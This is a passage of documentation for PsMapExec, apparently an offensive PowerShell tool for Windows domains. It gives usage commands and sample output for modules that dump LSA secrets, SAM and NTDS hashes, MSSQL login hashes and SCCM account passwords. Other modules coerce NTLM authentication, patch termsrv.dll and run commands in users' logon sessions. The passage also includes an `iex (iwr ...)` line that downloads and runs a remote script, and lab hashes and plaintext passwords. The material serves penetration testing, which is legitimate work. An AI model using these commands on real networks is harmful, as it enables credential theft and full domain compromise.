Password  : __:J^>H-xSm#Vz1*Bo )h.UAW6/g"imk+w?]e `)(d6v,s\A`,<>serEzD$b./<w&9P,2ZP3ayU'U(T&k@2Oq8/SXQbtOUA?gBOO\!+)uqvW
TMz5Up7wJq\o

-[SRV2012.security.local]-

Username  : security\srv2012$
NTLM      : d167e284b82d44414b3eb49cab3c98db
Password  : -0P,Nv[ =1)%0&y,q!nfe-5>8,;k1an%w'*<k8\3oahnOo:Ix=h_lQH5W]&Lx*1UBx7)DC.peI77)MYqY*>1q&sj%6SAq?v-%rJwZ^sJwYeQ
#6`jffD)$9Y2


-------------------------------------- All collected NTLM User Hashes (Unique) --------------------------------------

SECURITY\Administrator:602f5c34346bc946f9ac2c0922cd9ef6
SECURITY\arbiter:58a478135a93ac3bf058a5ea0e8fdb71

---------------------------------------------------------------------------------------------------------------------
```

&nbsp;

&nbsp;

<a name="lsa"></a>
## > LSA

Executes Mimikatz's `lsadump::secrets` on the target system.

Output for each system is stored in `$pwd\PME\LSA\`

### Optional Parameters

| Parameter     | Value | Description                        |
|--------------|-------|------------------------------------|
| -ShowOutput  | N/A   | Displays each target's output to the console |
| -SuccessOnly | N/A   | Display only successful results    |

### Usage

```powershell
# Standard execution
PsMapExec [Method] -Targets [Targets] -Module LSA -ShowOutput
```

&nbsp;

> Example Output
```
PS > PsMapExec wmi -Targets all -Module lsa -ShowOutput

WMI   10.10.10.12     Security-CA.security.local    Windows Server 2019 Standard      [+] SUCCESS
OtkMCEyH(powershell) # token::elevate
TOkEn ID  : 0
usER namE : 
SID NaME  : NT AUTHORITY\SYSTEM

<-- Snip -->

Local name : SECURITY-CA ( S-1-5-21-3711964894-3574166338-3279816048 )
Domain name : SECURITY ( S-1-5-21-1201573619-2117991115-2379797238 )
doMAin fQDN : security.local

SubSystEm PoLicY : 1.18
Key (LSA) : 1, default {5ccec7da-ce6c-f1a1-1603-bd620f5adf8e}
  [00] {5ccec7da-ce6c-f1a1-1603-bd620f5adf8e} 089155f9725437690724e850c8a7a766b9e4b47f08b1d683d7d7875149fc3ed6

seCReT  : $MACHINE.ACC
cur/text: Ys4QWFKbb`D3U%,8xzZzB4B<Ld*EUMR2\vr-=PjrqVMq<L4)t+,9S3`+3(7kN`F:>RKK]MNj(L?*zpuw=Ik;VTOF>rT5pWm*q6@hb=T!i2rm(i
Y^Axteh`2C
    NtLm:6e0028f4965e20e922fde677e40f9831
    SHA1:c54987aa5b2a5b61b2cb8395ee1b17d391028fe0
old/text: Ys4QWFKbb`D3U%,8xzZzB4B<Ld*EUMR2\vr-=PjrqVMq<L4)t+,9S3`+3(7kN`F:>RKK]MNj(L?*zpuw=Ik;VTOF>rT5pWm*q6@hb=T!i2rm(i
Y^Axteh`2C
    NtLm:6e0028f4965e20e922fde677e40f9831
    SHA1:c54987aa5b2a5b61b2cb8395ee1b17d391028fe0

seCReT  : DPAPI_SYSTEM
cur/Hex : 01 00 00 00 52 a2 71 88 6b f2 a2 67 64 64 3c 02 aa 93 9a 9f d8 2d e2 a0 76 3f d1 33 9e 98 7d f7 2c a8 b0 09 d0
 d1 77 e6 09 5f 75 d2 
    full: 52a271886bf2a26764643c02aa939a9fd82de2a0763fd1339e987df72ca8b009d0d177e6095f75d2
    m/u : 52a271886bf2a26764643c02aa939a9fd82de2a0 / 763fd1339e987df72ca8b009d0d177e6095f75d2
old/Hex : 01 00 00 00 38 7f 34 6e fb 32 df d3 ba 41 46 89 89 ce 36 16 08 65 20 cc 63 5e 11 dd 43 93 10 ab 45 0b 4a 60 6d
 52 1d 9b 26 06 67 cd 
    full: 387f346efb32dfd3ba41468989ce3616086520cc635e11dd439310ab450b4a606d521d9b260667cd
    m/u : 387f346efb32dfd3ba41468989ce3616086520cc / 635e11dd439310ab450b4a606d521d9b260667cd

seCReT  : NL$KM
cur/Hex : eb dc cc 16 6c 51 90 4d 94 74 3b 1e 89 df e1 ad 88 20 f9 c5 83 34 d4 bb 93 98 41 b2 6e d2 83 2b 68 5b b7 e3 b8
 0d d6 00 d4 75 6d 71 0a 87 a0 d0 83 80 f6 13 1a 26 a9 20 d9 f2 e6 26 7a 82 46 ff 
old/Hex : eb dc cc 16 6c 51 90 4d 94 74 3b 1e 89 df e1 ad 88 20 f9 c5 83 34 d4 bb 93 98 41 b2 6e d2 83 2b 68 5b b7 e3 b8
 0d d6 00 d4 75 6d 71 0a 87 a0 d0 83 80 f6 13 1a 26 a9 20 d9 f2 e6 26 7a 82 46 ff
```

&nbsp;

&nbsp;

<a name="mdf"></a>
## > MDF

This module creates a Volume Shadow Copy of the running MSSQL database, allowing the master.mdf file to be safely copied even while in use. It then extracts the login password hashes found within the master database ready to be cracked with hashcat.

Based on [Invoke-MDF](https://github.com/The-Viper-One/Invoke-DumpMDF)  
Which is based on the original work of [XPN](https://github.com/xpn/Powershell-PostExploitation/blob/master/Invoke-MDFHashes/Get-MDFHashes.ps1)

| Parameter    | Value   | Description |
|-------------|---------|-------------|
| -ShowOutput | N/A     | Displays each target's output to the console |
| -SuccessOnly | N/A    | Display only successful results |

### Usage

```powershell
# Standard execution
PsMapExec [Method] -Targets [Targets] -Module MDF -ShowOutput
```

&nbsp;

> Example Output
```
PsMapExec WinRM -Targets servers -Module mdf -ShowOutput

WinRM   172.16.109.187  sql03.final.com    Windows Server 2019 Standard   [+] SUCCESS
[+] Database successfully copied to: C:\Users\tina\AppData\Local\632364668.mdf

Name  : sa
Value : 0x020050B40C7843AC5C196F9375549D3566583A5C5D2E888353D0C3F9C973446A0

WinRM   172.16.109.188  sql11.final.com    Windows Server 2019 Standard   [+] SUCCESS
[+] Database successfully copied to: C:\Users\tina\AppData\Local\1390080740.mdf

Name  : sa
Value : 0x02003D821CF3B3D1DE294A3CFED043AD755B33D3258A39A706B3AA282F72A81D50
```

&nbsp;

&nbsp;

<a name="multiRDP"></a>
## > MultiRDP

### Description

Patches termsrv.dll on the remote host to allow for Muliple RDP connections. 

### Optional Parameters

| Parameter    | Value   | Description |
|-------------|---------|-------------|
| -SuccessOnly | N/A    | Display only successful results |
| -Option | `MultiRDP:Enable`   | Enables MultiRDP |
| -Option | `MultiRDP:Disable`   | Disables MultiRDP |

### Usage

```powershell
# Standard execution
PsMapExec [Method] -Targets [Targets] -Module MultiRDP -Option MultiRDP:Enable -ShowOutput
```

&nbsp;

> Example Output
```
PS > PsMapExec SMB -Targets Workstations -Module MultiRDP -Option MultiRDP:Enable -ShowOutput

SMB  192.168.56.199  GOAD-WS08   ESSOS.LOCAL   Windows 10 Pro   [+] SUCCESS

[*] Starting MultiRDP enable process...
[*] The Remote Desktop Services (TermService) has been stopped successfully.
[*] Owner of termsrv.dll: NT AUTHORITY\SYSTEM

SUCCESS: The file (or folder): "C:\Windows\System32\termsrv.dll" now owned by user "ESSOS\GOAD-WS08$".
processed file: C:\Windows\System32\termsrv.dll
Successfully processed 1 files; Failed processing 0 files

[*] Detected OS: Windows 10
[*] The file is already patched. No changes are needed.

[*] MultiRDP has been enabled
```

&nbsp;

&nbsp;

<a name="notepad"></a>
## > Notepad

This module searches for stored data in various applications in the following locations as referenced in the table below;

| Application               | Location |
|---------------------------|----------|
| Notepad++                 | `C:\Users\<UserProfile>\AppData\Roaming\Notepad++\backup\` |
| Notepad (Windows 11/Server 2025) | `C:\Users\<UserProfile>\AppData\Local\Packages\Microsoft.WindowsNotepad_*\LocalState\TabState\` |
| Visual Studio Code        | `C:\Users\<UserProfile>\AppData\Roaming\Code\Backups` |
| PowerShell_ISE           | `C:\Users\<UserProfile>\AppData\Local\Microsoft_Corporation\powershell_ise*\` |


Default behavior in Windows 11 and Windows Server 2025 is to store Notepad files on disk in binary files. This module will attempt to extract readable strings from these files.

For each system output is stored in `$pwd\PME\PME\Notepad\`

### Optional Parameters

| Parameter     | Value | Description                        |
|--------------|-------|------------------------------------|
| -ShowOutput  | N/A   | Displays each target's output to the console |
| -SuccessOnly | N/A   | Display only successful results    |

### Usage

```powershell
# Standard execution
PsMapExec [Method] -Targets [Targets] -Module Notepad -ShowOutput
```

&nbsp;

> Example Output

```
PS > PsMapExec wmi -Targets all -Module notepad -ShowOutput

WMI   10.10.10.12     Security-CA.security.local    Windows Server 2019 Standard      [*] NO RESULTS
WMI   10.10.10.4      WS-Applocker.security.local   Windows 11 Pro                    [+] SUCCESS
=========================================================================================
File Path: C:\Users\moe\AppData\Local\Packages\Microsoft.WindowsNotepad_8wekyb3d8bbwe\LocalState\TabState\2d94e1de-9248-
48e6-8ef4-63f9ec35c778.bin

Must change the domain admin password to something longer than 5 characters..
=========================================================================================

WMI   10.10.10.6      MSSQL02.security.local        Windows Server 2019 Standard      [+] SUCCESS
=========================================================================================
File Path: C:\Users\Administrator.SECURITY\AppData\Roaming\Notepad++\backup\new 1@2025-05-21_202358

SSH password for finance server:  P~@Sw0rd!)!
=========================================================================================
File Path: C:\Users\Administrator.SECURITY\AppData\Roaming\Notepad++\backup\new 2@2025-05-21_202414

user1@security.local
user2@security.local
user3@security.local
user4@security.local
=========================================================================================

WMI   10.10.10.17     MSSQL01.security.local        Windows Server 2022 Standard      [*] NO RESULTS
WMI   10.10.10.111    DC02.security.local           Windows Server 2019 Standard      [*] NO RESULTS
```

&nbsp;

&nbsp;

<a name="ntds"></a>
## > NTDS

Executes Mimikatz's `lsadump::dcsync` on the target system. Parses the NTDS file to replicate Secretsdump output. No files are created on disk on the target system.

Output for each system is stored in `$pwd\PME\DCSync\DCSync_Full_Dump`

**Note:** There should be a link here to DCSync method as the outcome is the same.

### Optional Parameters

| Parameter     | Value | Description |
|--------------|-------|-------------|
| -NoParse     | N/A   | Will omit parsing output from the method. Will simply extract the NTDS file in a hashcat-friendly format |
| -Rainbow     | N/A   | When provided, collected hashes will be compared against an online database ([ntlm.pw](https://ntlm.pw)) |
| -ShowOutput  | N/A   | Displays each target's output to the console |
| -SuccessOnly | N/A   | Display only successful results |

### Usage

```powershell
# Standard execution
PsMapExec [Method] -Targets [Targets] -Module NTDS -ShowOutput
```

&nbsp;

> Example Output
```
PS > PsMapExec wmi -Targets DC02 -Module NTDS -ShowOutput

WMI   10.10.10.111    DC02.security.local   Windows Server 2019 Standard   [+] SUCCESS

DC01$::aad3b435b51404eeaad3b435b51404ee:04b219f63c94d1405ce3d11b64dcafe3:::
krbtgt::aad3b435b51404eeaad3b435b51404ee:bca1f3ee9cb3b27da08a2d754fffff7d:::
Administrator::aad3b435b51404eeaad3b435b51404ee:602f5c34346bc946f9ac2c0922cd9ef6:::
SECURITY-CA$::aad3b435b51404eeaad3b435b51404ee:6e0028f4965e20e922fde677e40f9831:::
WS-APPLOCKER$::aad3b435b51404eeaad3b435b51404ee:8d827964afd7526ebd1c9fddbd85f899:::

<-- Snip -->
```

### Parsing
PsMapExec parses the results from the NTDS dump and presents them in a digestible, structured format. Based on the findings, the parsed data will typically follow a layout similar to the example below:

```
C:\Users\moe\PME\DCSync\DCSync_Full_Dump
└── DC02.security.local-NTDS_Parsed_92853
    ├── Computer Data
    │   └── Computer-Hashes.txt

    ├── Full NTDS Dump
    │   └── DC02.security.local-NTDS.txt

    └── User Data
        ├── 1.All-User-Hashes.txt
        ├── 1.Enabled-User-Hashes.txt
        ├── 2.All-Users-With-Empty-Passwords.txt
        ├── 2.Enabled-Users-With-Empty-Passwords.txt
        ├── 3.All-Users-With-Password-As-Account-Name.txt
        ├── 3.Enabled-Users-With-Password-As-Account-Name.txt
        └── 4.Enabled-Users-With-Identical-Passwords.txt
```

### Purpose of Parsing

The goal of parsing is twofold:

1. **Password Cracking Prep**  
   - Hashcat-ready files for cracking.
   - Split into:
     - Full NTDS dump.
     - Separate user and computer hash lists.

2. **Client-Facing Findings**  
   Suitable for inclusion in reports or assessments:

   - Users with **empty passwords** (enabled and disabled).
   - Users with **empty passwords** (enabled only).
   - Users where the **password matches the `sAMAccountName`** (enabled and disabled).
   - Users where the **password matches the `sAMAccountName`** (enabled only).
   - Enabled users **sharing identical passwords** (password reuse across accounts).


&nbsp;

&nbsp;


<a name="rdp"></a>
## > RDP

Enable or Disable RDP on the remote system

### Optional Parameters

| Parameter    | Value | Description                                 |
| ------------ | ----- | ------------------------------------------- |
| -ShowOutput  | N/A   | Displays each targets output to the console |
| -SuccessOnly | N/A   | Display only successful results             |
| -Option | rdp:enable   | Enables RDP on the remote system            |
| -Option | rdp:disable  | Disables RDP on the remote system            |

### Usage

```powershell
# Enable RDP on remote systems
PsMapExec [Method] -Targets [Targets] -Module RDP -Option "RDP:Enable"

# Disable RDP on remote systems
PsMapExec [Method] -Targets [Targets] -Module RDP -Option "RDP:Disable"
```

&nbsp;

> Example Output
```
PS > PsMapExec wmi -Targets all -module rdp -Option rdp:disable

WMI   192.168.56.10   KINGSLANDING   SEVENKINGDOMS.LOCAL         Windows Server 2019 Datacenter Evaluation   [+] SUCCESS
The operation completed successfully.

WMI   192.168.56.21   THE-EYRIE      SEVENKINGDOMS.LOCAL         Windows Server 2019 Datacenter Evaluation   [+] SUCCESS
The operation completed successfully.
```



&nbsp;

&nbsp;


<a name="ntlm"></a>
## > NTLM

**Note:** Does not currently working against Windows Server 2008 / Windows 7 / Windows Server 2012&#x20;


This module builds upon the [SessionExec](https://viperone.gitbook.io/pentest-everything/psmapexec/modules/sessionexec) module. Whereby, execution on a remote host will force each user logon session to authenticate to a locally hosted web sever and obtain the users NTLMv1 or NTLMv2 hash.

This modules code is based on a fork of [Get-NetNTLM](https://github.com/The-Viper-One/Get-NetNTLM).


If you wish to relay hashes or capture them with Inveigh or Responder, instead use the [SessionRelay](https://viperone.gitbook.io/pentest-everything/psmapexec/modules/sessionrelay) module.


For example, assuming the below output. We can see the remote host currently has the users standarduser and srv2019-admin within existing logon sessions. PsMapExec will attempt to obtain each users NTLMv1 or NTLMv2 hash.

```
C:\Users\SRV2019-Admin>quser
 USERNAME              SESSIONNAME        ID  STATE   IDLE TIME  LOGON TIME
 standarduser                              1  Disc            7  04/08/2024 17:14
 srv2019-admin         console             2  Active      none   04/08/2024 17:18
```

Output for  NTLM is stored `$PWD\PME\NTLM\`

### Optional Parameters

| Parameter    | Value | Description                                 |
| ------------ | ----- | ------------------------------------------- |
| -ShowOutput  | N/A   | Displays each targets output to the console |
| -SuccessOnly | N/A   | Display only successful results             |

### Usage

```powershell
PsMapExec [Method] -Targets [Targets] -Module ntlm -ShowOutput
```

&nbsp;

> Example Output
```
PS > PsMapExec wmi -Targets all -Module ntlm -ShowOutput

WMI   10.10.10.12     Security-CA.security.local    Windows Server 2019 Standard      [*] NO RESULTS
WMI   10.10.10.111    DC02.security.local           Windows Server 2019 Standard      [*] NO RESULTS
WMI   10.10.10.6      MSSQL02.security.local        Windows Server 2019 Standard      [+] SUCCESS
​
[*] Invoking Command as [User:administrator] [Session ID:1]
​
Administrator::MSSQL02:46ED092BE14DE3FF00000000000000000000000000000000:151D5DA5BBF70C3D2A6F8A7C2C5473E736B3F0E9DA0F5B9A
:1122334455667788

WMI   10.10.10.100    DC01.security.local           Windows Server 2022 Standard      [+] SUCCESS
​
[*] Invoking Command as [User:administrator] [Session ID:1]
​
Administrator::SECURITY:1122334455667788:CCD670E128260F9FE8F610915C24D211:0101000000000000272E21392DCADB0134E80284C92EBB
D9000000000200060053004D0042000100160053004D0042002D0054004F004F004C004B00490054000400120073006D0062002E006C006F00630061
006C000300280073006500720076006500720032003000300033002E0073006D0062002E006C006F00630061006C000500120073006D0062002E006C
006F00630061006C00080030003000000000000000000000000030000013B772B7A0FA1926CDE3212F78A280C82E41321D016AD18D0B811E2169FA20
450A001000000000000000000000000000000000000900300048005400540050002F0044004300300031002E00730065006300750072006900740079
002E006C006F00630061006C000000000000000000
​
[*] Invoking Command as [User:moe] [Session ID:2]
​
Moe::SECURITY:1122334455667788:C0223697E5F206B9CBE817506D6EB194:0101000000000000439C823C2DCADB01EC3597FF5D556FE400000000
0200060053004D0042000100160053004D0042002D0054004F004F004C004B00490054000400120073006D0062002E006C006F00630061006C000300
280073006500720076006500720032003000300033002E0073006D0062002E006C006F00630061006C000500120073006D0062002E006C006F006300
61006C00080030003000000000000000010000000020000013B772B7A0FA1926CDE3212F78A280C82E41321D016AD18D0B811E2169FA20450A001000
000000000000000000000000000000000900300048005400540050002F0044004300300031002E00730065006300750072006900740079002E006C00
6F00630061006C000000000000000000
```

### Parsing
This module's parsing output provides a high-level summary of which user hashes were captured on which systems, along with an indication of whether each hash is NTLMv1 or NTLMv2.

> Example Outout (Parsing)
```
Parsing Results

-[DC01.security.local-NTLM]-

Obtained NTLMv2 hash for Administrator
Obtained NTLMv2 hash for Moe

-[MSSQL02.security.local-NTLM]-

Obtained NTLMv1 hash for Administrator

[*] Outputting all NTLMv2 results to C:\Users\moe\PME\NTLM\All-NTLMv2.txt
[*] Outputting all NTLMv1 results to C:\Users\moe\PME\NTLM\All-NTLMv1.txt
[!] You can check to see if the NTLMv1 password is known against https://shuck.sh/get-shucking.php
```

&nbsp;

&nbsp;

<a name="sam"></a>
## > SAM

Dumps SAM credentials for each target system using a heavily modified version of Invoke-[NTLMExtract.ps1](https://raw.githubusercontent.com/BC-SECURITY/Empire/main/empire/server/data/module_source/credentials/Invoke-NTLMExtract.ps1).

For each system output is stored in $pwd\PME\PME\SAM\\

### Optional Parameters

| Parameter     | Value | Description |
|--------------|-------|-------------|
| -NoParse     | N/A   | Will omit parsing output from each system and checks for which SAM hashes are valid on multiple systems |
| -Rainbow     | N/A   | When provided, collected SAM hashes will be compared against an online database ([ntlm.pw](https://ntlm.pw)) |
| -ShowOutput  | N/A   | Displays each target's output to the console |
| -SuccessOnly | N/A   | Display only successful results |

### Usage
```powershell
# Standard execution
PsMapExec [Method] -Targets [Targets] -Module SAM -ShowOutput
```

&nbsp;

> Example Output
```
PS > PsMapExec winrm -Targets all -Module sam -ShowOutput

WinRM   10.10.10.111    DC02.security.local           Windows Server 2019 Standard      [+] SUCCESS
Administrator:500:aad3b435b51404eeaad3b435b51404ee:2b576acbe6bcfda7294d6bd18041b8fe:::

WinRM   10.10.10.17     MSSQL01.security.local        Windows Server 2022 Standard      [+] SUCCESS
Administrator:500:aad3b435b51404eeaad3b435b51404ee:58a478135a93ac3bf058a5ea0e8fdb71:::
MSSQL_Admin:1000:aad3b435b51404eeaad3b435b51404ee:9bff06fe611486579fb74037890fda96:::

WinRM   10.10.10.12     Security-CA.security.local    Windows Server 2019 Standard      [+] SUCCESS
Administrator:500:aad3b435b51404eeaad3b435b51404ee:58a478135a93ac3bf058a5ea0e8fdb71:::

WinRM   10.10.10.6      MSSQL02.security.local        Windows Server 2019 Standard      [+] SUCCESS
Administrator:500:aad3b435b51404eeaad3b435b51404ee:58a478135a93ac3bf058a5ea0e8fdb71:::
MSSQL_Admin:1000:aad3b435b51404eeaad3b435b51404ee:9bff06fe611486579fb74037890fda96:::
```

### Parsing

PsMapExec parses the results from each system and presents them in a readable, digestible format. It identifies systems that are reusing SAM hashes and outputs all collected hashes in a hashcat-compatible format.

Each hash is prefixed with the system name it was extracted from, making identification easier without compromising hashcat compatibility.

&nbsp;

> Example Output (Parsing)
```
------------------------- Hashes which are valid on multiple computers -------------------------

Computers: MSSQL01, MSSQL02
MSSQL_Admin:aad3b435b51404eeaad3b435b51404ee:9bff06fe611486579fb74037890fda96:::

Computers: MSSQL01, MSSQL02, Security-CA, SRV2012
Administrator:aad3b435b51404eeaad3b435b51404ee:58a478135a93ac3bf058a5ea0e8fdb71:::

Computers: DC01, DC02
Administrator:aad3b435b51404eeaad3b435b51404ee:2b576acbe6bcfda7294d6bd18041b8fe:::

------------------------------ All collected SAM Hashes ----------------------------------------

[DC01]Administrator:500:aad3b435b51404eeaad3b435b51404ee:2b576acbe6bcfda7294d6bd18041b8fe:::
[DC02]Administrator:500:aad3b435b51404eeaad3b435b51404ee:2b576acbe6bcfda7294d6bd18041b8fe:::
[MSSQL01]Administrator:500:aad3b435b51404eeaad3b435b51404ee:58a478135a93ac3bf058a5ea0e8fdb71:::
[MSSQL01]MSSQL_Admin:1000:aad3b435b51404eeaad3b435b51404ee:9bff06fe611486579fb74037890fda96:::
[MSSQL02]Administrator:500:aad3b435b51404eeaad3b435b51404ee:58a478135a93ac3bf058a5ea0e8fdb71:::
[MSSQL02]MSSQL_Admin:1000:aad3b435b51404eeaad3b435b51404ee:9bff06fe611486579fb74037890fda96:::
[Security-CA]Administrator:500:aad3b435b51404eeaad3b435b51404ee:58a478135a93ac3bf058a5ea0e8fdb71:::
[SRV2012]Administrator:500:aad3b435b51404eeaad3b435b51404ee:58a478135a93ac3bf058a5ea0e8fdb71:::

------------------------------------------------------------------------------------------------
```

&nbsp;

&nbsp;

<a name="sccm"></a>
## > SCCM

Dumps local SCCM secrets for Network Access Account credentials and Task sequence data. Collected information is automatically parsed and organized where it will be stored in `$PWD\PME\SCCM\`.

### Optional Parameters

| Parameter     | Value | Description |
|--------------|-------|-------------|
| -NoParse     | N/A   | Will omit parsing output from each system. |
| -ShowOutput  | N/A   | Displays each target's output to the console. |
| -SuccessOnly | N/A   | Display only successful results. |

### Usage

```powershell
PsMapExec [Method] -Targets [Targets] -Module sccm -ShowOutput
```

&nbsp;

> Example Output
```
PS > PsMapExec WinRM -Targets sccm-distro -Module sccm -ShowOutput

WinRM   10.2.10.12      sccm-distro.ludus.domain   Windows Server 2022 Standard Evaluation   [+] SUCCESS

< -- Snip -- >

[+] Found 2 Network Access Account(s)
[+] Decrypting network access account credentials

    guidMasterKey    : {ea477cba-d82d-48e4-8ee2-d99a8740c7df}
    size             : 266
    flags            : 0x00000000
    algHash/algCrypt : 32782 (CALG_SHA_512) / 26128 (CALG_AES_256)
    description      :
    guidMasterKey    : {ea477cba-d82d-48e4-8ee2-d99a8740c7df}
    size             : 250
    flags            : 0x00000000
    algHash/algCrypt : 32782 (CALG_SHA_512) / 26128 (CALG_AES_256)
    description      :


    Network Access Username: ludus\sccm_naa_2
    Network Access Password: password123


    guidMasterKey    : {ea477cba-d82d-48e4-8ee2-d99a8740c7df}
    size             : 250
    flags            : 0x00000000
    algHash/algCrypt : 32782 (CALG_SHA_512) / 26128 (CALG_AES_256)
    description      :
    guidMasterKey    : {ea477cba-d82d-48e4-8ee2-d99a8740c7df}
    size             : 250
    flags            : 0x00000000
    algHash/algCrypt : 32782 (CALG_SHA_512) / 26128 (CALG_AES_256)
    description      :


    Network Access Username: ludus\sccm_naa
    Network Access Password: Password123


[+] Found 2 Task Sequence(s)
[+] Decrypting Task Sequences

    guidMasterKey    : {ea477cba-d82d-48e4-8ee2-d99a8740c7df}
    size             : 8042
    flags            : 0x00000000
    algHash/algCrypt : 32782 (CALG_SHA_512) / 26128 (CALG_AES_256)
    description      :


[+]    Task Sequence:


<sequence version="3.10">
  <step type="SMS_TaskSequence_RunPowerShellScriptAction" name="Run PowerShell Script" description=""
runIn="WinPEandFullOS" successCodeList="0 3010" retryCount="0" runFromNet="false">
    <action>OSDRunPowerShellScript.exe</action>
    <defaultVarList>
      <variable name="OSDRunPowerShellScriptExecutionPolicy" property="ExecutionPolicy">AllSigned</variable>
      <variable name="OSDRunPowerShellScriptOutputVariableName" property="OutputVariableName">
      </variable>
      <variable name="OSDRunPowerShellScriptParameters" property="Parameters">
      </variable>
      <variable name="_SMSTSRunPowerShellAsUser" property="RunAsUser">false</variable>
      <variable name="OSDRunPowerShellScriptSourceScript" property="SourceScript">//4kA <--Snip --> </variable>
      <variable name="OSDRunPowerShellScriptSuccessCodes" property="SuccessCodes" hidden="true">0 3010</variable>
      <variable name="SMSTSRunPowerShellUserName" property="UserName">
      </variable>
      <variable name="SMSTSRunPowerShellWorkingDirectory" property="WorkingDirectory">
      </variable>
    </defaultVarList>
  </step>
  <step type="SMS_TaskSequence_RunCommandLineAction" name="Map Second Network Drive" description=""
runIn="WinPEandFullOS" successCodeList="0 3010" retryCount="0" runFromNet="false">
    <action>smsswd.exe /run: powershell.exe /c net use Z: \\fileserver\adminshare /user:DOMAIN\saccount
Str0ngPASSW0rd___{{"}}</action>
    <defaultVarList>
      <variable name="CommandLine" property="CommandLine" hidden="true">powershell.exe /c net use Z:
\\fileserver\adminshare /user:DOMAIN\saccount Str0ngPASSW0rd___{{"}}</variable>
      <variable name="SMSTSDisableWow64Redirection" property="DisableWow64Redirection">false</variable>
      <variable name="SMSTSRunCommandLineOutputVariableName" property="OutputVariableName">
      </variable>
      <variable name="_SMSTSRunCommandLineAsUser" property="RunAsUser">false</variable>
      <variable name="SuccessCodes" property="SuccessCodes" hidden="true">0 3010</variable>
    </defaultVarList>
  </step>
  <step type="SMS_TaskSequence_RunCommandLineAction" name="Map network drive" description="" runIn="WinPEandFullOS"
successCodeList="0 3010" retryCount="0" runFromNet="false">
    <action>smsswd.exe /run: cmd.exe /c net use Z: \\fileserver\adminshare /user:DOMAIN\saccount P@ssw0rd123!</action>
    <defaultVarList>
      <variable name="CommandLine" property="CommandLine" hidden="true">cmd.exe /c net use Z: \\fileserver\adminshare
/user:DOMAIN\saccount P@ssw0rd123!</variable>
      <variable name="SMSTSDisableWow64Redirection" property="DisableWow64Redirection">false</variable>
      <variable name="SMSTSRunCommandLineOutputVariableName" property="OutputVariableName">
      </variable>
      <variable name="_SMSTSRunCommandLineAsUser" property="RunAsUser">false</variable>
      <variable name="SuccessCodes" property="SuccessCodes" hidden="true">0 3010</variable>
    </defaultVarList>
  </step>
</sequence>


< -- Snip -->
```

### Parsing
PsMapExec will attempt to automatically parse extracted data to give an overview of interesting snippets.

&nbsp;

> Example Output (Parsing)
```
Parsing Results

-[sccm-distro.ludus.domain]-

Task Sequences
Directory Path  : C:\Users\domainadmin\PME\SCCM\sccm-distro.ludus.domain
Task Sequences  : Found 2 Task Sequences and saved to XML
Possible Creds  : TaskSequence_0.xml, TaskSequence_1.xml <--- check for creds!

Network Access Accounts
NAA File Path   : C:\Users\domainadmin\PME\SCCM\sccm-distro.ludus.domain\NAA-Credentials.txt
NAA Credentials : ludus\sccm_naa:Password123
NAA Credentials : ludus\sccm_naa_2:password123
```
&nbsp;

&nbsp;

<a name="sessionexec"></a>
## > SessionExec

The SessionExec module is based on [Leo4j's SessionExec](https://github.com/Leo4j/SessionExec), it uses a PowerShell port of the code  [Invoke-SessionExec](https://github.com/The-Viper-One/Invoke-SessionExec).

This module will connect to the target system elevate to SYSETM and run a specified `-command` as each user on the system that exhibits a logon session.

For example, assuming the below output. We can see the remote host currently has the users moe and administrator with existing logon sessions. PsMapExec will execute a given command within each user context.

```
C:\Users\SRV2019-Admin>quser
 USERNAME              SESSIONNAME        ID  STATE   IDLE TIME  LOGON TIME
 standarduser                              1  Disc            7  04/08/2024 17:14
 srv2019-admin         console             2  Active      none   04/08/2024 17:18
```

Output for  SessionExec is stored `$PWD\PME\SCCM\`.

### Optional Parameters

| Parameter    | Value   | Description |
|-------------|---------|-------------|
| -Command    | Command | The command to run as each user. If not specified, a simple "whoami" will be executed. |
| -ShowOutput | N/A     | Displays each target's output to the console. |
| -SuccessOnly | N/A    | Display only successful results. |

### Usage


```powershell
PsMapExec [Method] -Targets [Targets] -Module SessionExec -ShowOutput
```

&nbsp;

> Example Output
```
PS > PsMapExec winrm -Targets all -Module SessionExec -ShowOutput

WinRM   10.10.10.111    DC02.security.local           Windows Server 2019 Standard      [*] NO RESULTS
WinRM   10.10.10.17     MSSQL01.security.local        Windows Server 2022 Standard      [*] NO RESULTS
WinRM   10.10.10.6      MSSQL02.security.local        Windows Server 2019 Standard      [+] SUCCESS
​
[*] Invoking Command as [User:administrator] [Session ID:1]
​
security\administrator

WinRM   10.10.10.100    DC01.security.local           Windows Server 2022 Standard      [+] SUCCESS
​
[*] Invoking Command as [User:administrator] [Session ID:1]
​
security\administrator
​
[*] Invoking Command as [User:moe] [Session ID:2]
​
security\moe
```

&nbsp;

&nbsp;

<a name="sessionrelay"></a>
## > SessionRelay

Creates a cmd.exe process as each user logon session on the remote system and connects back to a non-existent share to the host specified by `-ListenerIP`. This can then be used with tools such as Inveigh or Responder to capture NTLMv2 hashes, or with ntlmrelayx to relay captured hashes.

For example, assuming the below output. We can see the remote host currently has the users standarduser and srv2019-admin within existing logon sessions. PsMapExec can force each one of these users to to connect to a non-existing share on a listener and we can capture their NTLMv1 or NTLMv2 hashes.

```
C:\Users\Administrator.SECURITY> quser
 
 USERNAME              SESSIONNAME        ID  STATE   IDLE TIME  LOGON TIME
 moe                                       2  Disc            .  21/05/2025 14:33
 administrator         console             3  Active      none   21/05/2025 17:50
```

### Optional Parameters

| Parameter     | Value | Description                        |
|--------------|-------|------------------------------------|
| -ShowOutput  | N/A   | Displays each target's output to the console |
| -SuccessOnly | N/A   | Display only successful results    |

### Usage

Before using the module, ensure a listener (Inveigh, Ntlmrelayx, Responder) is running. The below example covers usage for capturing hashes with Inveigh.

```powershell
# Load Inveigh into memory
iex (iwr -UseBasicParsing https://raw.githubusercontent.com/Kevin-Robertson/Inveigh/master/Inveigh.ps1)

# Execute Inveigh (as admin), ensuring to specify the current systems IP address
Invoke-Inveigh -ConsoleOutput Y -NBNS Y -mDNS Y -HTTPS Y -Proxy Y -IP 10.10.10.11

# Run PsMapExec, ensuring -ListenerIP is set to the same IP address as above.
PsMapExec [Method] -Targets [Targets] -Module SessionRelay -ListenerIP 10.10.10.11
```

&nbsp;

> Example Output (PsMapExec)
```
PS > PsMapExec wmi -Targets MSSQL02 -Module SessionRelay -ShowOutput  -ListenerIP 10.10.10.11

[*] About to relay user Logon Sessions to the provided IP address [10.10.10.11]. Ensure Responder or Inveigh is running!

WMI   10.10.10.6      MSSQL02.security.local   Windows Server 2019 Standard   [+] SUCCESS

[+] Relaying as moe under Session ID:2
[+] Relaying as administrator under Session ID:3
```

&nbsp;

> Example Output (Inveigh Capture)
```
